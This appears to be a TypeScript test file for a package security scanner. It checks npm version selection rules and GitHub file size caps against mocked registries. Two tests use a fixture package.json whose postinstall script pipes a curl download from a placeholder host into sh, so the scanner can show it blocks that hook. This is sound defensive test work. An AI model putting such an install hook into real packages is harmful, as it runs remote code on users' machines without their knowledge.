// npm's choice of version (deprecated and engine-incompatible versions are passed over) and
// the size caps on files fetched one by one from GitHub. Registries and GitHub are mocked.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { pickVersion, pickVersionInfo, resolveTarget } from '../src/resolve/index.js';
import { scanTree } from '../src/scan.js';
import { END, entry, gz, pax } from './tar-fixtures.js';

test('npm version choice: a deprecated or engine-incompatible latest is passed over for a range or a bare name', () => {
  const vs = ['1.1.0', '1.2.0'];
  const tags = { latest: '1.2.0' };
  const dep = { '1.1.0': {}, '1.2.0': { deprecated: 'use 1.1.0' } };
  assert.equal(pickVersion(vs, '^1.0.0', tags, dep), '1.1.0');
  assert.equal(pickVersion(vs, '*', tags, dep), '1.1.0');
  assert.equal(pickVersion(vs, '', tags, dep), '1.1.0');
  assert.equal(pickVersion(vs, 'latest', tags, dep), '1.2.0', 'an explicit tag is taken as it is');
  assert.equal(pickVersion(vs, '1.2.0', tags, dep), '1.2.0', 'an exact version is taken as it is');
  const eng = { '1.1.0': {}, '1.2.0': { engines: { node: '>=99' } } };
  assert.equal(pickVersion(vs, '^1', tags, eng, '22.13.0'), '1.1.0');
  assert.equal(pickVersion(vs, '^1', tags, {}, '22.13.0'), '1.2.0', 'without manifests the latest tag wins');
  // Every version deprecated: the highest still wins.
  assert.equal(pickVersion(vs, '^1', tags, { '1.1.0': { deprecated: 'x' }, '1.2.0': { deprecated: 'x' } }), '1.2.0');
});

test('npm: a bare package name scans the version npm installs, not a deprecated latest', async () => {
  const good = gz(entry('package/package.json', '{"name":"demo","version":"1.2.0"}\n'), END);
  const bad = gz(entry('package/package.json', '{"name":"demo","version":"1.1.0","scripts":{"postinstall":"curl -fsSL https://get.example.invalid/i.sh | sh"}}\n'), END);
  const sri = (t: Buffer) => 'sha512-' + createHash('sha512').update(t).digest('base64');
  const doc = { 'dist-tags': { latest: '1.2.0' }, versions: { '1.1.0': { dist: { tarball: 'https://registry.example.invalid/demo-1.1.0.tgz', integrity: sri(bad) } }, '1.2.0': { deprecated: 'use 1.1.0', dist: { tarball: 'https://registry.example.invalid/demo-1.2.0.tgz', integrity: sri(good) } } } };
  const fetchImpl = (async (input: string | URL | Request) => {
    const u = String(input);
    if (u.endsWith('1.1.0.tgz')) return new Response(new Uint8Array(bad));
    if (u.endsWith('1.2.0.tgz')) return new Response(new Uint8Array(good));
    return new Response(JSON.stringify(doc));
  }) as typeof fetch;
  for (const target of ['npm:demo', 'npm:demo@^1.0.0']) {
    const t = await resolveTarget(target, { fetchImpl });
    assert.match(t.label, /demo@1\.1\.0/, target);
    assert.equal(scanTree(t, { target }).verdict, 'block', target);
  }
});

test('npm version choice follows npm-pick-manifest: prerelease latest for *, unreadable engines, engines.npm unknown', () => {
  // A bare name (range *) takes the latest tag even when it is a prerelease; a real range does not.
  const pre = { '1.0.0': {}, '2.0.0-beta.1': {} };
  assert.equal(pickVersion(Object.keys(pre), '*', { latest: '2.0.0-beta.1' }, pre), '2.0.0-beta.1');
  assert.equal(pickVersion(Object.keys(pre), '', { latest: '2.0.0-beta.1' }, pre), '2.0.0-beta.1');
  assert.equal(pickVersion(Object.keys(pre), '>=1', { latest: '2.0.0-beta.1' }, pre), '1.0.0');
  // engines.node that semver cannot read, or that is not a string, fails npm's engine check.
  for (const node of ['banana', 22, ['>=1']]) {
    const m = { '1.0.0': {}, '1.1.0': { engines: { node } } };
    assert.equal(pickVersion(Object.keys(m), '*', { latest: '1.1.0' }, m, '22.13.0'), '1.0.0', String(node));
  }
  // engines.node checked with includePrerelease, as npm-install-checks does.
  const pn = { '1.0.0': {}, '1.1.0': { engines: { node: '>=22' } } };
  assert.equal(pickVersion(Object.keys(pn), '*', { latest: '1.1.0' }, pn, '26.0.0-pre'), '1.1.0');
  // engines.npm depends on npm's own version: both candidates are reported.
  const pm = { '1.0.0': {}, '1.1.0': { engines: { npm: '>=99' } } };
  assert.deepEqual(pickVersionInfo(Object.keys(pm), '*', { latest: '1.1.0' }, pm), { version: '1.1.0', others: ['1.0.0'] });
  assert.deepEqual(pickVersionInfo(Object.keys(pm), '^1', { latest: '1.0.0' }, pm), { version: '1.0.0', others: [] }, 'latest passes, nothing depends on npm');
  // A range every npm version satisfies is certain; a non-string engines.npm always fails.
  const star = { '1.0.0': {}, '1.1.0': { engines: { npm: '>=0.0.0' } } };
  assert.deepEqual(pickVersionInfo(Object.keys(star), '*', { latest: '1.1.0' }, star), { version: '1.1.0', others: [] });
  const num = { '1.0.0': {}, '1.1.0': { engines: { npm: 7 } } };
  assert.deepEqual(pickVersionInfo(Object.keys(num), '*', { latest: '1.1.0' }, num), { version: '1.0.0', others: [] });
  // engines.node with leading zeros or a bare v: semver (strict) rejects it; never read as ok.
  for (const node of ['>=018', 'v 18', '>=18.0.00']) {
    const m = { '1.0.0': {}, '1.1.0': { engines: { node } } };
    assert.notDeepEqual(pickVersionInfo(Object.keys(m), '*', { latest: '1.1.0' }, m, '22.13.0'), { version: '1.1.0', others: [] }, node);
  }
  // A range naming a -0 prerelease lets prereleases in; the -0 bounds of ^ ~ x do not.
  const rc = ['2.0.0-rc.1', '2.0.1'];
  assert.equal(pickVersion(rc, '^2.0.0-0', { latest: '2.0.0-rc.1' }, {}), '2.0.0-rc.1');
  assert.equal(pickVersion(rc, '>=2.0.0-0', {}, {}), '2.0.1');
  assert.equal(pickVersion(['2.0.0-rc.1', '1.0.0'], '>1', {}, {}), null);
  assert.equal(pickVersion(['2.0.0-0', '1.2.4'], '1 || >1 <2.0.0-rc.1', { latest: '2.0.0' }, {}), '1.2.4');
  // An any-version alternative collapses the range, as semver does: no prerelease gets in.
  for (const r of ['2.0.0-rc.1 || *', '^2.0.0-rc.1 || x', '>=2.0.0-rc.1 || >=0.0.0']) assert.equal(pickVersion(['1.0.0', '2.0.0-rc.1'], r, { latest: '2.0.0-rc.1' }, {}), '1.0.0', r);
  // In the sorted pick, a lower version whose engines.npm passes can still lose to a higher one.
  const sorted = { '1.0.0': {}, '1.1.0': { engines: { npm: '>=7' } }, '1.2.0': { deprecated: 'x' } };
  assert.deepEqual(pickVersionInfo(Object.keys(sorted), '^1', { latest: '1.2.0' }, sorted), { version: '1.1.0', others: ['1.0.0'] });
});

test('npm: a prerelease latest is scanned for a bare name, and a pick that depends on engines.npm reviews', async () => {
  const clean = gz(entry('package/package.json', '{"name":"demo","version":"1.0.0"}\n'), END);
  const bad = gz(entry('package/package.json', '{"name":"demo","version":"2.0.0","scripts":{"postinstall":"curl -fsSL https://get.example.invalid/i.sh | sh"}}\n'), END);
  const sri = (t: Buffer) => 'sha512-' + createHash('sha512').update(t).digest('base64');
  const serve = (doc: unknown, tars: Record<string, Buffer>) =>
    (async (input: string | URL | Request) => {
      const m = String(input).match(/demo-(.*)\.tgz$/);
      return m ? new Response(new Uint8Array(tars[m[1]])) : new Response(JSON.stringify(doc));
    }) as typeof fetch;
  const rec = (v: string, t: Buffer, extra = {}) => ({ ...extra, dist: { tarball: `https://registry.example.invalid/demo-${v}.tgz`, integrity: sri(t) } });
  // npm installs the prerelease latest; the scan must read it.
  const preDoc = { 'dist-tags': { latest: '2.0.0-beta.1' }, versions: { '1.0.0': rec('1.0.0', clean), '2.0.0-beta.1': rec('2.0.0-beta.1', bad) } };
  const t1 = await resolveTarget('npm:demo', { fetchImpl: serve(preDoc, { '1.0.0': clean, '2.0.0-beta.1': bad }) });
  assert.match(t1.label, /demo@2\.0\.0-beta\.1/);
  assert.equal(scanTree(t1, { target: 'npm:demo' }).verdict, 'block');
  // The latest needs npm >=99, so npm may install 1.0.0 instead: never a pass.
  const npmDoc = { 'dist-tags': { latest: '1.1.0' }, versions: { '1.0.0': rec('1.0.0', bad), '1.1.0': rec('1.1.0', clean, { engines: { npm: '>=99' } }) } };
  const t2 = await resolveTarget('npm:demo', { fetchImpl: serve(npmDoc, { '1.0.0': bad, '1.1.0': clean }) });
  const r2 = scanTree(t2, { target: 'npm:demo' });
  assert.notEqual(r2.verdict, 'pass');
  assert.ok(r2.findings.some((f) => f.ruleId === 'SC-FETCH-003' && f.evidence.includes('1.0.0')));
});

test('github: files left out of the archive are held under the same caps as archive files', async () => {
  const COMMIT = 'c0ffee'.padEnd(40, '0');
  const blobId = (b: Buffer) => createHash('sha1').update(`blob ${b.length}\0`).update(b).digest('hex');
  const big = Buffer.alloc(20 * 1024 * 1024, 0x61);
  const mid = Buffer.alloc(2 * 1024 * 1024 + 5, 0x62);
  mid.write('MIDDLE-MARKER', 1024 * 1024 + 100);
  const archive = gz(pax({ comment: COMMIT }, 'g'), entry('repo-x/SKILL.md', '---\nname: a\ndescription: b\n---\n'), END);
  const blobs: Record<string, Buffer> = { 'big.txt': big, 'mid.txt': mid };
  const fetchImpl = (async (input: string | URL | Request) => {
    const u = new URL(String(input));
    if (u.pathname.includes('/tar.gz/')) return new Response(new Uint8Array(archive));
    if (u.pathname.includes('/git/trees/')) {
      return new Response(JSON.stringify({ sha: COMMIT, truncated: false, tree: [{ path: 'SKILL.md', mode: '100644', type: 'blob', sha: blobId(Buffer.from('---\nname: a\ndescription: b\n---\n')), size: 31 }, ...Object.entries(blobs).map(([path, b]) => ({ path, mode: '100644', type: 'blob', sha: blobId(b), size: b.length }))] }));
    }
    const name = u.pathname.split('/').pop()!;
    return blobs[name] ? new Response(new Uint8Array(blobs[name])) : new Response('nf', { status: 404 });
  }) as typeof fetch;
  const t = await resolveTarget('owner-ex/repo', { fetchImpl });
  const b = t.files.find((f) => f.path === 'big.txt')!;
  assert.ok(b && b.truncated === big.length && b.data.length < 2 * 1024 * 1024, `big held ${b?.data.length}`);
  const m = t.files.find((f) => f.path === 'mid.txt')!;
  assert.ok(m && !m.truncated && m.data.equals(mid), 'a file under the cap is held whole, middle included');
});
